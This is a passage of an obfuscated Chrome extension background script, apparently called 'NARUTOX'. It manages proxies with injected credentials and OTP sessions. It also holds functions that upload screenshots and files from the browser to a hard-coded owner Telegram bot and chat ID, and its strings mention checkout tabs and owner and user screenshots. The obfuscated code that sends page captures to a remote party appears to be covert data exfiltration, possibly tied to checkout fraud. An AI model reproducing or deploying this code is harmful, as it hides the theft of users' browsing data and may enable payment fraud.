        'diagnostics': _0x267c24[_0x19d65f(0x1d9)](getProxyDiagnostics)
    };
}
async function connectProxyLine(_0x4ac4de) {
    const _0x406f26 = _0x5a41ce, _0x8009a0 = {
            'BLwQq': function (_0xe762a8, _0x2bca85) {
                return _0xe762a8(_0x2bca85);
            },
            'KRyjE': function (_0x24f3bd) {
                return _0x24f3bd();
            },
            'cbRCq': function (_0x1993d1, _0x31cfc8, _0x5b8f59) {
                return _0x1993d1(_0x31cfc8, _0x5b8f59);
            },
            'WzUNd': function (_0x30694b) {
                return _0x30694b();
            },
            'NamPx': function (_0x225930, _0x2c08d2) {
                return _0x225930 + _0x2c08d2;
            },
            'WTgSa': _0x406f26(0x15d) + _0x406f26(0x2e6) + _0x406f26(0x179) + _0x406f26(0x41c) + _0x406f26(0xc0) + _0x406f26(0x349)
        }, _0x49e94c = await _0x8009a0[_0x406f26(0x18f)](testProxyLine, _0x4ac4de);
    if (!_0x49e94c['ok'])
        return _0x49e94c;
    _0x8009a0[_0x406f26(0x161)](resetProxyDiagnostics);
    const _0x1e1dca = await _0x8009a0[_0x406f26(0x94)](applyProxySettings, _0x49e94c[_0x406f26(0x2b7)], ![]);
    if (!_0x1e1dca['ok'])
        return _0x1e1dca;
    const _0x396981 = await _0x8009a0[_0x406f26(0x41f)](validateBrowserProxyConnection);
    if (!_0x396981['ok'])
        return await _0x8009a0[_0x406f26(0x41f)](disconnectProxy)[_0x406f26(0x3e2)](() => {
        }), {
            'ok': ![],
            'reason': _0x8009a0[_0x406f26(0x1a3)](_0x8009a0[_0x406f26(0x217)], _0x396981[_0x406f26(0x1e2)]),
            'attempts': _0x396981[_0x406f26(0x2e8)] || [],
            'diagnostics': _0x8009a0[_0x406f26(0x41f)](getProxyDiagnostics)
        };
    const _0x5bd44b = {
        ..._0x49e94c[_0x406f26(0x2b7)],
        'browserIp': _0x396981['ip'],
        'connectedAt': new Date()[_0x406f26(0x281) + 'g']()
    };
    activeProxyCache = _0x5bd44b, await chrome[_0x406f26(0x381)][_0x406f26(0x124)][_0x406f26(0x3b4)]({ [ACTIVE_PROXY_KEY]: _0x5bd44b });
    try {
        const _0x2853b5 = await chrome[_0x406f26(0x381)][_0x406f26(0x124)][_0x406f26(0x17f)]([LIVE_PROXIES_KEY]), _0x5ec05a = Array[_0x406f26(0x2aa)](_0x2853b5[LIVE_PROXIES_KEY]) ? _0x2853b5[LIVE_PROXIES_KEY] : [], _0x2312b2 = [
                _0x5bd44b,
                ..._0x5ec05a[_0x406f26(0x286)](_0x2dda7d => _0x2dda7d && _0x2dda7d[_0x406f26(0xf4)] !== _0x49e94c[_0x406f26(0x2b7)][_0x406f26(0xf4)])
            ];
        await chrome[_0x406f26(0x381)][_0x406f26(0x124)][_0x406f26(0x3b4)]({ [LIVE_PROXIES_KEY]: _0x2312b2 });
    } catch (_0xcea57f) {
    }
    return {
        'ok': !![],
        'result': _0x5bd44b
    };
}
async function disconnectProxy() {
    const _0x5a38cc = _0x5a41ce, _0x5e8d97 = {
            'HUrur': _0x5a38cc(0x3fb),
            'VtniA': _0x5a38cc(0x324),
            'UZhve': _0x5a38cc(0x3ab) + _0x5a38cc(0x205) + _0x5a38cc(0x452) + 'e'
        }, _0x4b002d = _0x5e8d97[_0x5a38cc(0x1c8)][_0x5a38cc(0x3e8)]('|');
    let _0x315195 = -0x5e7 * 0x3 + -0x22 * -0x4 + 0x112d;
    while (!![]) {
        switch (_0x4b002d[_0x315195++]) {
        case '0':
            await chrome[_0x5a38cc(0x381)][_0x5a38cc(0x124)][_0x5a38cc(0x3b4)]({ [ACTIVE_PROXY_KEY]: null });
            continue;
        case '1':
            activeProxyCache = null;
            continue;
        case '2':
            return { 'ok': !![] };
        case '3':
            await chrome[_0x5a38cc(0x259)][_0x5a38cc(0x439)][_0x5a38cc(0x285)]({ 'scope': _0x5e8d97[_0x5a38cc(0x3e9)] });
            continue;
        case '4':
            if (!chrome[_0x5a38cc(0x259)] || !chrome[_0x5a38cc(0x259)][_0x5a38cc(0x439)])
                return {
                    'ok': ![],
                    'reason': _0x5e8d97[_0x5a38cc(0x308)]
                };
            continue;
        }
        break;
    }
}
async function restoreActiveProxy() {
    const _0x4fd589 = _0x5a41ce, _0x4ede39 = {
            'iAlxM': function (_0x3de8d8) {
                return _0x3de8d8();
            },
            'xmxWC': function (_0x12bd6f, _0x45941f, _0x32b492) {
                return _0x12bd6f(_0x45941f, _0x32b492);
            }
        }, _0x2d69c9 = await _0x4ede39[_0x4fd589(0x23c)](loadActiveProxyCache);
    _0x2d69c9 && _0x2d69c9[_0x4fd589(0xf4)] && await _0x4ede39[_0x4fd589(0x12e)](applyProxySettings, _0x2d69c9, ![])[_0x4fd589(0x3e2)](() => {
    });
}
chrome[_0x5a41ce(0x1db)] && chrome[_0x5a41ce(0x1db)][_0x5a41ce(0xbd) + _0x5a41ce(0xc6)] && chrome[_0x5a41ce(0x1db)][_0x5a41ce(0xbd) + _0x5a41ce(0xc6)][_0x5a41ce(0x25e) + 'r']((_0x34857a, _0x2a774b) => {
    const _0x56dedf = _0x5a41ce, _0x339621 = {
            'vyQUp': function (_0xa931cc, _0x1b5050) {
                return _0xa931cc === _0x1b5050;
            },
            'iJfYC': function (_0x1b72c2, _0x357972) {
                return _0x1b72c2(_0x357972);
            },
            'cjlTi': function (_0x2709d2, _0x19091c) {
                return _0x2709d2(_0x19091c);
            },
            'qWqhV': function (_0x17a1d8, _0x5a2452) {
                return _0x17a1d8(_0x5a2452);
            },
            'YGoZF': function (_0x1c021f, _0x40eea1) {
                return _0x1c021f !== _0x40eea1;
            },
            'BFEXc': function (_0x792dae, _0x19760a) {
                return _0x792dae(_0x19760a);
            },
            'soxLz': function (_0x2673c1, _0x48d704) {
                return _0x2673c1(_0x48d704);
            },
            'qhyAb': function (_0x362d59, _0x6f229) {
                return _0x362d59(_0x6f229);
            },
            'FaLGG': function (_0x25ca63) {
                return _0x25ca63();
            }
        }, _0x207a7a = _0x438abc => {
            const _0x276e63 = _0x2847;
            _0x34857a && _0x339621[_0x276e63(0x30e)](_0x34857a[_0x276e63(0x402)], !![]) && (proxyAuthChallengeCount += 0x2527 + 0x5 * 0x5d + 0x23 * -0x11d, lastProxyAuthChallenge = {
                'host': _0x339621[_0x276e63(0x3af)](String, _0x34857a?.[_0x276e63(0x149)]?.[_0x276e63(0x128)] || ''),
                'port': _0x339621[_0x276e63(0x13c)](Number, _0x34857a?.[_0x276e63(0x149)]?.[_0x276e63(0x384)] || 0x3 * -0x5fc + 0xc57 + -0x1 * -0x59d),
                'realm': _0x339621[_0x276e63(0x31b)](String, _0x34857a?.[_0x276e63(0xa9)] || ''),
                'time': new Date()[_0x276e63(0x281) + 'g']()
            });
            if (!_0x34857a || _0x339621[_0x276e63(0x351)](_0x34857a[_0x276e63(0x402)], !![]) || !_0x438abc || !_0x438abc[_0x276e63(0x171)] || !_0x438abc[_0x276e63(0x314)]) {
                _0x339621[_0x276e63(0x1e4)](_0x2a774b, {});
                return;
            }
            _0x339621[_0x276e63(0x3d1)](_0x2a774b, {
                'authCredentials': {
                    'username': _0x339621[_0x276e63(0x277)](String, _0x438abc[_0x276e63(0x171)]),
                    'password': _0x339621[_0x276e63(0x1e4)](String, _0x438abc[_0x276e63(0x314)])
                }
            });
        };
    if (activeProxyCache) {
        _0x339621[_0x56dedf(0x277)](_0x207a7a, activeProxyCache);
        return;
    }
    _0x339621[_0x56dedf(0x110)](loadActiveProxyCache)[_0x56dedf(0x421)](_0x207a7a)[_0x56dedf(0x3e2)](() => _0x2a774b({}));
}, { 'urls': [_0x5a41ce(0xf8)] }, [_0x5a41ce(0x330) + _0x5a41ce(0x3be)]);
chrome[_0x5a41ce(0x259)] && chrome[_0x5a41ce(0x259)][_0x5a41ce(0x119) + 'or'] && chrome[_0x5a41ce(0x259)][_0x5a41ce(0x119) + 'or'][_0x5a41ce(0x25e) + 'r'](_0x10a024 => {
    const _0x2f10af = _0x5a41ce, _0x255844 = {
            'uTMFt': function (_0x39f7b5, _0x5e28df) {
                return _0x39f7b5(_0x5e28df);
            }
        };
    _0x255844[_0x2f10af(0x219)](setLastProxyError, _0x10a024)[_0x2f10af(0x3e2)](() => {
    });
});
chrome[_0x5a41ce(0x381)][_0x5a41ce(0x3a2)][_0x5a41ce(0x25e) + 'r']((_0x5bd1e9, _0x2aa2a2) => {
    const _0x3cc4bd = _0x5a41ce, _0x389e33 = {
            'mIgeR': function (_0x46b62e, _0x400f08) {
                return _0x46b62e !== _0x400f08;
            },
            'ssoxi': _0x3cc4bd(0x124)
        };
    if (_0x389e33[_0x3cc4bd(0x3d2)](_0x2aa2a2, _0x389e33[_0x3cc4bd(0x3fe)]))
        return;
    _0x5bd1e9[ACTIVE_PROXY_KEY] && (activeProxyCache = _0x5bd1e9[ACTIVE_PROXY_KEY][_0x3cc4bd(0x13b)] || null);
}), loadActiveProxyCache();
function generateOtpCode() {
    const _0x464a45 = _0x5a41ce, _0x22b44b = {
            'Pjnks': function (_0xc3f20c, _0x9f466) {
                return _0xc3f20c(_0x9f466);
            },
            'mLyMH': function (_0x374122, _0x3f1b33) {
                return _0x374122 + _0x3f1b33;
            },
            'giZJZ': function (_0x43b11e, _0x5dad13) {
                return _0x43b11e * _0x5dad13;
            }
        };
    return _0x22b44b[_0x464a45(0x29d)](String, Math[_0x464a45(0x14b)](_0x22b44b[_0x464a45(0x113)](0x1bc83 + 0x20b1 + -0x6 * 0xe6e, _0x22b44b[_0x464a45(0x3a9)](Math[_0x464a45(0x17a)](), -0xd8e0 + 0x9 * -0x1d069 + 0x1ee831))));
}
function generateSessionLabel() {
    const _0x436755 = _0x5a41ce, _0x2b8404 = {
            'wkAio': function (_0x5793ba, _0x75f6e2) {
                return _0x5793ba + _0x75f6e2;
            },
            'TJLRR': _0x436755(0x3f3)
        };
    return _0x2b8404[_0x436755(0x3bb)](_0x2b8404[_0x436755(0x2cd)], Math[_0x436755(0x17a)]()[_0x436755(0x74)](0x6c1 * 0x4 + -0x1 * -0xe82 + -0x2962)[_0x436755(0x170)](0x81 * -0x26 + -0x77 * 0x41 + 0x315f, 0x3 * -0x608 + 0x2 * -0xc5e + 0x2adc)[_0x436755(0x10e) + 'e']());
}
async function getOtpState() {
    const _0x1976a4 = _0x5a41ce, _0x4a4a8b = {
            'MRRVb': function (_0x364920, _0x576449) {
                return _0x364920(_0x576449);
            },
            'jtKlu': function (_0x2b950a, _0x2ba166) {
                return _0x2b950a > _0x2ba166;
            },
            'REzAL': function (_0xa1c6d2, _0x262985) {
                return _0xa1c6d2 === _0x262985;
            },
            'ltvKI': function (_0x2db323, _0x1c8359) {
                return _0x2db323(_0x1c8359);
            },
            'AkxRB': function (_0x5d09ed, _0x4db982) {
                return _0x5d09ed(_0x4db982);
            },
            'SgbKl': function (_0x5880be, _0xd7f659) {
                return _0x5880be(_0xd7f659);
            },
            'opmTc': function (_0x40ac6e, _0x5412c2) {
                return _0x40ac6e(_0x5412c2);
            }
        };
    try {
        const _0x2ab180 = await chrome[_0x1976a4(0x381)][_0x1976a4(0x124)][_0x1976a4(0x17f)]([
                OTP_VERIFIED_KEY,
                OTP_CHAT_ID_KEY,
                OTP_CODE_KEY,
                OTP_EXPIRES_KEY,
                OTP_VERIFIED_AT_KEY,
                OTP_SESSION_LABEL_KEY
            ]), _0x29aaa7 = _0x4a4a8b[_0x1976a4(0x43b)](Number, _0x2ab180[OTP_EXPIRES_KEY] || 0x1 * -0x1885 + -0x42 * 0x4d + 0x2c5f * 0x1), _0x16da04 = !!_0x29aaa7 && _0x4a4a8b[_0x1976a4(0x22e)](Date[_0x1976a4(0x22a)](), _0x29aaa7);
        return {
            'verified': _0x4a4a8b[_0x1976a4(0x306)](_0x2ab180[OTP_VERIFIED_KEY], !![]),
            'chatId': _0x4a4a8b[_0x1976a4(0x39f)](String, _0x2ab180[OTP_CHAT_ID_KEY] || ''),
            'code': _0x4a4a8b[_0x1976a4(0x39b)](String, _0x2ab180[OTP_CODE_KEY] || ''),
            'expiresAt': _0x29aaa7,
            'expired': _0x16da04,
            'verifiedAt': _0x4a4a8b[_0x1976a4(0x1bb)](String, _0x2ab180[OTP_VERIFIED_AT_KEY] || ''),
            'sessionLabel': _0x4a4a8b[_0x1976a4(0x376)](String, _0x2ab180[OTP_SESSION_LABEL_KEY] || '')
        };
    } catch (_0x12b7ae) {
        return {
            'verified': ![],
            'chatId': '',
            'code': '',
            'expiresAt': 0x0,
            'expired': ![],
            'verifiedAt': '',
            'sessionLabel': ''
        };
    }
}
async function getOtpVerified() {
    const _0x23bec8 = _0x5a41ce, _0x2a82fd = {
            'uarFT': function (_0x32b335) {
                return _0x32b335();
            },
            'RwlIE': function (_0x328838, _0x2ea2ab) {
                return _0x328838 === _0x2ea2ab;
            }
        }, _0x34f2b6 = await _0x2a82fd[_0x23bec8(0x262)](getOtpState);
    return _0x2a82fd[_0x23bec8(0x97)](_0x34f2b6[_0x23bec8(0x12b)], !![]);
}
async function invalidateOtpSession() {
    const _0x5acf8c = _0x5a41ce;
    try {
        await chrome[_0x5acf8c(0x381)][_0x5acf8c(0x124)][_0x5acf8c(0x3b4)]({
            [OTP_VERIFIED_KEY]: ![],
            [OTP_CODE_KEY]: '',
            [OTP_EXPIRES_KEY]: 0x192b + 0x227d + 0x8 * -0x775,
            [OTP_VERIFIED_AT_KEY]: '',
            [OTP_SESSION_LABEL_KEY]: ''
        });
    } catch (_0x3c9739) {
    }
}
async function sendTelegramMessage(_0x3c74a, _0x2c5cd7, _0x588bc6) {
    const _0x3e0927 = _0x5a41ce, _0x12873b = {
            'FJdYk': function (_0x215e56, _0x4e0240, _0x1a4bfc) {
                return _0x215e56(_0x4e0240, _0x1a4bfc);
            },
            'gynDY': function (_0x253a92, _0x2e5399) {
                return _0x253a92 + _0x2e5399;
            },
            'IPiNo': function (_0x19ac66, _0x54f751) {
                return _0x19ac66 + _0x54f751;
            },
            'gEGbl': _0x3e0927(0x206) + _0x3e0927(0x1b1) + _0x3e0927(0x25d),
            'tFKYl': _0x3e0927(0x323) + 'ge',
            'IDSao': _0x3e0927(0x101),
            'mZmuE': _0x3e0927(0x105) + _0x3e0927(0x2fb),
            'MLXWF': _0x3e0927(0xb0),
            'fFutv': function (_0x475ba1, _0x452d5e) {
                return _0x475ba1 || _0x452d5e;
            }
        }, _0x2926b8 = await _0x12873b[_0x3e0927(0x3df)](fetch, _0x12873b[_0x3e0927(0x241)](_0x12873b[_0x3e0927(0x2e7)](_0x12873b[_0x3e0927(0x42e)], OWNER_TG_BOT_TOKEN), _0x12873b[_0x3e0927(0xed)]), {
            'method': _0x12873b[_0x3e0927(0x44b)],
            'headers': { 'Content-Type': _0x12873b[_0x3e0927(0x1d0)] },
            'body': JSON[_0x3e0927(0x33f)]({
                'chat_id': _0x3c74a,
                'text': _0x2c5cd7,
                'parse_mode': _0x12873b[_0x3e0927(0x366)],
                'disable_web_page_preview': _0x12873b[_0x3e0927(0x2f8)](_0x588bc6, ![])
            })
        });
    return _0x2926b8[_0x3e0927(0x43a)]();
}
async function setTelegramUiState(_0x1b5f99, _0xd4e93d) {
    const _0x39de7c = _0x5a41ce, _0x314ab3 = {
            'yRHNX': function (_0x59444c, _0x5c946e) {
                return _0x59444c(_0x5c946e);
            },
            'ORMDb': function (_0x2eb3d7, _0xde05b3) {
                return _0x2eb3d7 || _0xde05b3;
            },
            'QNgoT': function (_0x4ac310, _0x223050) {
                return _0x4ac310(_0x223050);
            }
        };
    try {
        await chrome[_0x39de7c(0x381)][_0x39de7c(0x124)][_0x39de7c(0x3b4)]({
            [TG_STATUS_KEY]: _0x314ab3[_0x39de7c(0x181)](String, _0x314ab3[_0x39de7c(0x319)](_0x1b5f99, '')),
            [TG_ERROR_KEY]: _0x314ab3[_0x39de7c(0x216)](String, _0x314ab3[_0x39de7c(0x319)](_0xd4e93d, '')),
            [TG_TIME_KEY]: new Date()[_0x39de7c(0x281) + 'g']()
        });
    } catch (_0x27719b) {
    }
}
function escapeHtml(_0x39cbff) {
    const _0x149f49 = _0x5a41ce, _0x4caec8 = {
            'NruYm': function (_0x2b8bbb, _0x16bd31) {
                return _0x2b8bbb(_0x16bd31);
            },
            'CdbOA': _0x149f49(0x34c),
            'rMbeR': _0x149f49(0x266),
            'yuWby': _0x149f49(0xa2),
            'AsDUG': _0x149f49(0x2ba),
            'fWXNy': _0x149f49(0x1d3)
        };
    return _0x4caec8[_0x149f49(0x127)](String, _0x39cbff)[_0x149f49(0x424)](/&/g, _0x4caec8[_0x149f49(0x3d9)])[_0x149f49(0x424)](/</g, _0x4caec8[_0x149f49(0x8a)])[_0x149f49(0x424)](/>/g, _0x4caec8[_0x149f49(0x273)])[_0x149f49(0x424)](/"/g, _0x4caec8[_0x149f49(0x14e)])[_0x149f49(0x424)](/'/g, _0x4caec8[_0x149f49(0xd4)]);
}
function _0x2847(_0x301151, _0x224323) {
    _0x301151 = _0x301151 - (-0x21f1 + -0x24ab + 0x4 * 0x11c3);
    const _0x2933b1 = _0x233d();
    let _0x480a69 = _0x2933b1[_0x301151];
    return _0x480a69;
}
function dataUrlToBlob(_0x372c83) {
    const _0x160c6b = _0x5a41ce, _0x22bee6 = {
            'CaPyb': function (_0xecba11, _0x4f3e13) {
                return _0xecba11 !== _0x4f3e13;
            },
            'OgWOT': _0x160c6b(0x96),
            'NJSWk': _0x160c6b(0x221),
            'qaiNW': function (_0x33d000, _0x61444e) {
                return _0x33d000(_0x61444e);
            },
            'ZsvIS': function (_0x3bb71b, _0x506fba) {
                return _0x3bb71b < _0x506fba;
            }
        };
    if (_0x22bee6[_0x160c6b(0x1d6)](typeof _0x372c83, _0x22bee6[_0x160c6b(0x3c1)]))
        return null;
    const _0x8d468b = _0x372c83[_0x160c6b(0xa5)](/^data:([^;]+);base64,(.+)$/);
    if (!_0x8d468b)
        return null;
    const _0x981f60 = _0x8d468b[0x647 * 0x1 + -0x114f + 0xb09] || _0x22bee6[_0x160c6b(0x2b3)], _0x533a3b = _0x8d468b[0x1f * 0xc7 + 0x18d3 + 0x1 * -0x30ea] || '', _0x51bc18 = _0x22bee6[_0x160c6b(0x1b6)](atob, _0x533a3b), _0x5b91c8 = new Uint8Array(_0x51bc18[_0x160c6b(0x3c6)]);
    for (let _0x3ce1eb = 0x7 * 0x8d + -0xb67 + 0x78c; _0x22bee6[_0x160c6b(0x40a)](_0x3ce1eb, _0x51bc18[_0x160c6b(0x3c6)]); _0x3ce1eb++) {
        _0x5b91c8[_0x3ce1eb] = _0x51bc18[_0x160c6b(0x2b4)](_0x3ce1eb);
    }
    return new Blob([_0x5b91c8], { 'type': _0x981f60 });
}
async function sendTelegramPhoto(_0x19d62e, _0x1de1e3, _0x596021) {
    const _0x184b65 = _0x5a41ce, _0x21afc9 = {
            'Zkbfa': function (_0x1d55da, _0x442587) {
                return _0x1d55da(_0x442587);
            },
            'fXiFg': _0x184b65(0x1b4) + _0x184b65(0x3e4) + _0x184b65(0x2ac),
            'mdppV': _0x184b65(0x191),
            'Ncokh': _0x184b65(0x1af),
            'UEoll': _0x184b65(0x2a7) + _0x184b65(0x3cd),
            'dnSoB': _0x184b65(0x38a),
            'iJitV': _0x184b65(0x133),
            'OWbMi': _0x184b65(0xb0),
            'gihCr': function (_0x49b88e, _0x30f698, _0x5163e6) {
                return _0x49b88e(_0x30f698, _0x5163e6);
            },
            'vNUNk': function (_0x49d584, _0x3c7227) {
                return _0x49d584 + _0x3c7227;
            },
            'rKoCZ': function (_0x429c38, _0x41e10b) {
                return _0x429c38 + _0x41e10b;
            },
            'miDYS': _0x184b65(0x206) + _0x184b65(0x1b1) + _0x184b65(0x25d),
            'qUTNS': _0x184b65(0x3ee),
            'nXHRY': _0x184b65(0x101)
        }, _0xed3b10 = _0x21afc9[_0x184b65(0x215)](dataUrlToBlob, _0x1de1e3);
    if (!_0xed3b10)
        return {
            'ok': ![],
            'description': _0x21afc9[_0x184b65(0x98)]
        };
    const _0x313611 = new FormData();
    _0x313611[_0x184b65(0x316)](_0x21afc9[_0x184b65(0x15e)], _0x19d62e), _0x313611[_0x184b65(0x316)](_0x21afc9[_0x184b65(0x13d)], _0xed3b10, _0x21afc9[_0x184b65(0xf2)]);
    _0x596021 && (_0x313611[_0x184b65(0x316)](_0x21afc9[_0x184b65(0x16f)], _0x21afc9[_0x184b65(0x215)](String, _0x596021)[_0x184b65(0x170)](-0x629 + -0x1965 + 0x1f8e, 0x1a + 0x23 * 0x25 + -0x129)), _0x313611[_0x184b65(0x316)](_0x21afc9[_0x184b65(0x354)], _0x21afc9[_0x184b65(0x146)]));
    const _0x29c70a = await _0x21afc9[_0x184b65(0x3de)](fetch, _0x21afc9[_0x184b65(0x407)](_0x21afc9[_0x184b65(0x1ea)](_0x21afc9[_0x184b65(0x22f)], OWNER_TG_BOT_TOKEN), _0x21afc9[_0x184b65(0x2e5)]), {
        'method': _0x21afc9[_0x184b65(0x245)],
        'body': _0x313611
    });
    return _0x29c70a[_0x184b65(0x43a)]();
}
async function sendTelegramDocument(_0x4e4175, _0x171f9c, _0x587a2e) {
    const _0x4f2bf1 = _0x5a41ce, _0xd38152 = {
            'QvgOz': function (_0xdc92cd, _0x12a39e) {
                return _0xdc92cd(_0x12a39e);
            },
            'GCdsP': _0x4f2bf1(0x1b4) + _0x4f2bf1(0x3e4) + _0x4f2bf1(0x2ac),
            'CCivO': _0x4f2bf1(0x191),
            'iGKSl': _0x4f2bf1(0x1cd),
            'IjdKM': _0x4f2bf1(0x2a7) + _0x4f2bf1(0x458),
            'emzBF': _0x4f2bf1(0x38a),
            'ZtIep': function (_0x4964c1, _0x480c17) {
                return _0x4964c1(_0x480c17);
            },
            'OXFlv': _0x4f2bf1(0x133),
            'DHtPj': _0x4f2bf1(0xb0),
            'HAWLm': function (_0x24c8de, _0x1da84e, _0x26bd36) {
                return _0x24c8de(_0x1da84e, _0x26bd36);
            },
            'OWlpV': function (_0x29e723, _0x21e44a) {
                return _0x29e723 + _0x21e44a;
            },
            'KDNqW': _0x4f2bf1(0x206) + _0x4f2bf1(0x1b1) + _0x4f2bf1(0x25d),
            'sOePk': _0x4f2bf1(0x383) + _0x4f2bf1(0x367),
            'jezyS': _0x4f2bf1(0x101)
        }, _0x4ff922 = _0xd38152[_0x4f2bf1(0x2f5)](dataUrlToBlob, _0x171f9c);
    if (!_0x4ff922)
        return {
            'ok': ![],
            'description': _0xd38152[_0x4f2bf1(0x3ed)]
        };
    const _0x5be1e = new FormData();
    _0x5be1e[_0x4f2bf1(0x316)](_0xd38152[_0x4f2bf1(0x32b)], _0x4e4175), _0x5be1e[_0x4f2bf1(0x316)](_0xd38152[_0x4f2bf1(0x1ff)], _0x4ff922, _0xd38152[_0x4f2bf1(0x141)]);
    _0x587a2e && (_0x5be1e[_0x4f2bf1(0x316)](_0xd38152[_0x4f2bf1(0x1eb)], _0xd38152[_0x4f2bf1(0x142)](String, _0x587a2e)[_0x4f2bf1(0x170)](0x1 * 0x2059 + -0x4 * -0x14a + -0x2581 * 0x1, 0x1db4 + -0x8c3 * -0x1 + -0x207 * 0x11)), _0x5be1e[_0x4f2bf1(0x316)](_0xd38152[_0x4f2bf1(0x104)], _0xd38152[_0x4f2bf1(0x26e)]));
    const _0x22eadd = await _0xd38152[_0x4f2bf1(0x11b)](fetch, _0xd38152[_0x4f2bf1(0x11f)](_0xd38152[_0x4f2bf1(0x11f)](_0xd38152[_0x4f2bf1(0x3e0)], OWNER_TG_BOT_TOKEN), _0xd38152[_0x4f2bf1(0xb1)]), {
        'method': _0xd38152[_0x4f2bf1(0x3f2)],
        'body': _0x5be1e
    });
    return _0x22eadd[_0x4f2bf1(0x43a)]();
}
function isRestrictedTabUrl(_0x3facab) {
    const _0x499ca4 = _0x5a41ce, _0x42634e = {
            'SrpHm': _0x499ca4(0x72),
            'xbBvP': _0x499ca4(0x2d2) + _0x499ca4(0x150),
            'HgJHB': _0x499ca4(0x3d3),
            'rLQKD': _0x499ca4(0x436),
            'vYixO': _0x499ca4(0x3f5) + _0x499ca4(0x3a8) + _0x499ca4(0xa0),
            'PyiJj': _0x499ca4(0x399) + _0x499ca4(0x425) + _0x499ca4(0x1fb) + _0x499ca4(0x372)
        };
    if (!_0x3facab)
        return !![];
    return _0x3facab[_0x499ca4(0x395)](_0x42634e[_0x499ca4(0x278)]) || _0x3facab[_0x499ca4(0x395)](_0x42634e[_0x499ca4(0x27d)]) || _0x3facab[_0x499ca4(0x395)](_0x42634e[_0x499ca4(0x29a)]) || _0x3facab[_0x499ca4(0x395)](_0x42634e[_0x499ca4(0x3bd)]) || _0x3facab[_0x499ca4(0x35f)](_0x42634e[_0x499ca4(0x2f7)]) || _0x3facab[_0x499ca4(0x35f)](_0x42634e[_0x499ca4(0x298)]);
}
async function tryOpenPanelViaMessage(_0x12903a) {
    const _0x1a5236 = _0x5a41ce, _0x4b5a95 = { 'imYWS': _0x1a5236(0x382) + _0x1a5236(0x88) };
    try {
        const _0x1e9d82 = await chrome[_0x1a5236(0x34b)][_0x1a5236(0x23a) + 'e'](_0x12903a, { 'type': _0x4b5a95[_0x1a5236(0x27b)] }, { 'frameId': 0x0 });
        return !!(_0x1e9d82 && _0x1e9d82['ok']);
    } catch (_0x273427) {
        return ![];
    }
}
async function hasPanelOverlay(_0xff350c) {
    const _0x36e69b = _0x5a41ce;
    try {
        const _0x1e0cb = await chrome[_0x36e69b(0x375)][_0x36e69b(0x13e) + _0x36e69b(0x320)]({
            'target': {
                'tabId': _0xff350c,
                'allFrames': ![]
            },
            'func': () => !!document[_0x36e69b(0x2d6) + _0x36e69b(0x39d)](_0x36e69b(0x360) + _0x36e69b(0x35e) + _0x36e69b(0x363))
        });
        return !!(_0x1e0cb && _0x1e0cb[-0x89 * -0x43 + -0xb10 + -0x18cb] && _0x1e0cb[-0x13 * 0xf4 + -0xb5 * 0x12 + 0x1ed6][_0x36e69b(0x2b7)]);
    } catch (_0x3fc84e) {
        return ![];
    }
}
function _0x233d() {
    const _0x6f10c2 = [
        'on/?fields',
        'rm-urlenco',
        'biOUw',
        'fBqhV',
        'UGIuQ',
        'yggqP',
        'ailed',
        'g?format=j',
        'Vcxrb',
        'ected',
        'qtkYX',
        'iled',
        'type',
        'Ypgqv',
        'PyiJj',
        'onInstalle',
        'HgJHB',
        'pnYEY',
        'state-erro',
        'Pjnks',
        'in\x205\x20minut',
        'JLrKg',
        'rage.js',
        'st\x20success',
        'REENSHOT',
        'adCsG',
        'Owner\x20scre',
        'createElem',
        'TqNWB',
        'narutox-su',
        'kPbga',
        'NARUTOX_TO',
        'isArray',
        'lmIEm',
        'ata',
        'expired',
        'kLaRD',
        'xmlhttpreq',
        '>\x20<code>',
        'NxhvQ',
        'EMGtt',
        'NJSWk',
        'charCodeAt',
        'dzcrF',
        'wVMbb',
        'result',
        'NARUTOX_sa',
        'Honzz',
        '&quot;',
        'SOzlE',
        'NARUTOX_ot',
        'at\x20ID\x20form',
        'State\x20chec',
        'UBMIT',
        'AEofS',
        'cyiXb',
        'es</i>\x0a<i>',
        'URL',
        'SItVF',
        'Proxy\x20is\x20n',
        'dEpSj',
        'rules',
        'oxy',
        'vyQre',
        'cINOL',
        'n/x-www-fo',
        'wUpfh',
        'TJLRR',
        'uDrtN',
        'YcgTe',
        'xAlSh',
        'is\x20proxy\x20c',
        'chrome-ext',
        'setAttribu',
        'wGpzu',
        'rZtOl',
        'querySelec',
        't\x20failed',
        'kKiXX',
        'NpCGD',
        'already\x20ex',
        'YOnEN',
        '\x20fails.\x20Th',
        'fault-pfp',
        'ljZrx',
        'UQgTa',
        'NARUTOX_mu',
        'kjjPy',
        'NPBNs',
        'unknown',
        'NARUTOX-de',
        'qUTNS',
        'live\x20in\x20ch',
        'IPiNo',
        'attempts',
        'text',
        't\x20tab',
        'documentEl',
        'http://ip-',
        'NdvJn',
        'CkNUv',
        'ect\x20failed',
        'qffdj',
        'runtime',
        't\x20tab\x20foun',
        'NARUTO\x20scr',
        'gLvls',
        'QvgOz',
        'M_PREVIEW',
        'vYixO',
        'fFutv',
        'NUorj',
        'windowId',
        'n/json',
        'src',
        'esLvG',
        'error',
        'aCXSB',
        'href',
        'yesQl',
        'AbortError',
        'OQlvW',
        'zLsbF',
        'OVOPE',
        'REzAL',
        'WyvUY',
        'UZhve',
        'org?format',
        'zrhOw',
        'meta',
        '.png',
        'IIWea',
        'vyQUp',
        'No\x20user\x20ch',
        'FSoDP',
        'create',
        'XeFPa',
        'b\x20or\x20windo',
        'password',
        'Chrome\x20cou',
        'append',
        'GcIaf',
        'tent.js',
        'ORMDb',
        'ery\x20failed',
        'qWqhV',
        'content',
        'meric\x20chat',
        'CgnIN',
        'wner\x20send\x20',
        'ipt',
        'Nllec',
        'd\x20failed',
        '/sendMessa',
        'regular',
        'npJJJ',
        'NARUTOX_MI',
        'DOCUMENT',
        'ZGdkT',
        'ZvsDU',
        'onMessage',
        'CCivO',
        'ibleTab',
        'Telegram\x20s',
        'NARUTOX_GE',
        '\x20message\x20f',
        'asyncBlock',
        'otp',
        'FFSCREEN',
        'is\x20not\x20con',
        'mInfo',
        'p_code',
        'http://api',
        'eckout\x20tab',
        'OttDH',
        'rwlaY',
        'Ggteh',
        'User\x20scree',
        'No\x20checkou',
        'aHjPo',
        'IPBOARD',
        'stringify',
        '8633984447',
        '\x20<code>',
        'p_expires',
        'ot\x20live',
        'uKJJS',
        'KVsbU',
        'nshot\x20send',
        'jNBaN',
        'quality',
        'onnect:\x20',
        'script',
        'tabs',
        '&amp;',
        'rFHVW',
        'spjCO',
        'modifyHead',
        'getContext',
        'YGoZF',
        '\x20OTP\x20in\x20yo',
        'PntFa',
        'iJitV',
        'aZxzH',
